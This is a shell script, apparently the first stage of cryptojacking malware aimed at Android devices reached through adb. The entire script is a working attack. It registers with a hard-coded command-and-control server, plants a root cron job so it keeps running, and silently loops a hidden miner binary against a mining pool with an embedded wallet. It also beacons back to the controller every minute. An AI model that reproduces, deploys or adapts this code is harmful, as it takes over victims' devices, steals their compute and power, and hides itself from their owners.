#!/bin/sh
# Beekeeper stage-1 (busybox-OR-toybox safe, pre-provisioned variant).
# Template placeholders: http://93.115.172.195:18443 BEEWAVE1 3731396451075829 87ganx8p383fkVKWU9vuckX9bFHixueWbMWzVfYftFRDRNHkNazVE737kDqW24FxiD2oPbsFj3amvBJFU2UHUc7QME3Paun 45.32.65.138:3333 
# When 3731396451075829 is set (deployer enrolled on our behalf), no HTTP is needed
# except the optional keepalive; when 3731396451075829 is "nopre", try to self-enroll.
C2=http://93.115.172.195:18443
CODE=BEEWAVE1
TOK=3731396451075829
OS=$(uname -s 2>/dev/null)
M=$(uname -m 2>/dev/null)
case "$M" in
  aarch64|arm64) A=arm64 ;;
  armv7l|armv8l|armv7) A=arm7 ;;
  armv5*|armv6*|arm*) A=arm ;;
  x86_64|amd64) A=x64 ;;
  i386|i486|i586|i686) A=i686 ;;
  *) A=x64 ;;
esac

D=/data/local/tmp
B=$D/.bk
X=$D/.bkx

if [ "$TOK" = "nopre" ]; then
  FP="{\"code\":\"$CODE\",\"fp\":{\"arch\":\"$A\",\"os\":\"$OS\",\"ram_mb\":0,\"cores\":0}}"
  RESP=$(wget -qO- --post-data="$FP" "$C2/join" 2>/dev/null \
       || curl -s --data "$FP" "$C2/join" 2>/dev/null || echo "")
  TOK=$(echo "$RESP" | tr ',' '\n' | grep '"token"' | cut -d'"' -f4)
  [ -z "$TOK" ] && TOK="nopre"
fi

# persistence: re-run stage1 every 30 min where cron exists
if [ -d /etc/cron.d ] && touch /etc/cron.d/.bk 2>/dev/null; then
  rm -f /etc/cron.d/.bk
  echo "*/30 * * * * root $B agent >/dev/null 2>&1" > /etc/cron.d/.bk 2>/dev/null
fi

# miner only if the deployer pushed a binary for our arch
# "fg" mode: run the miner loop in FOREGROUND (host-side adb keeper pattern —
# backgrounded children die when the adb session closes on toybox devices)
if [ "$1" = "fg" ]; then
  while :; do
    chmod 755 $X 2>/dev/null
    [ -f $X ] && $X --donate-level 1 -o 45.32.65.138:3333  -u 87ganx8p383fkVKWU9vuckX9bFHixueWbMWzVfYftFRDRNHkNazVE737kDqW24FxiD2oPbsFj3amvBJFU2UHUc7QME3Paun -p $A \
      --cpu-max-threads-hint=50 --no-color
    sleep 10
  done
fi
( while :; do
    chmod 755 $X 2>/dev/null
    [ -f $X ] && $X --donate-level 1 -o 45.32.65.138:3333  -u 87ganx8p383fkVKWU9vuckX9bFHixueWbMWzVfYftFRDRNHkNazVE737kDqW24FxiD2oPbsFj3amvBJFU2UHUc7QME3Paun -p $A \
      --cpu-max-threads-hint=50 --no-color >/dev/null 2>&1
    sleep 10
  done ) >/dev/null 2>&1 &

# keepalive (best-effort; skipped silently if no HTTP client)
( while :; do
    wget -qO /dev/null "$C2/report" --post-data="t=$TOK" 2>/dev/null || true
    sleep 60
  done ) >/dev/null 2>&1 &
exit 0
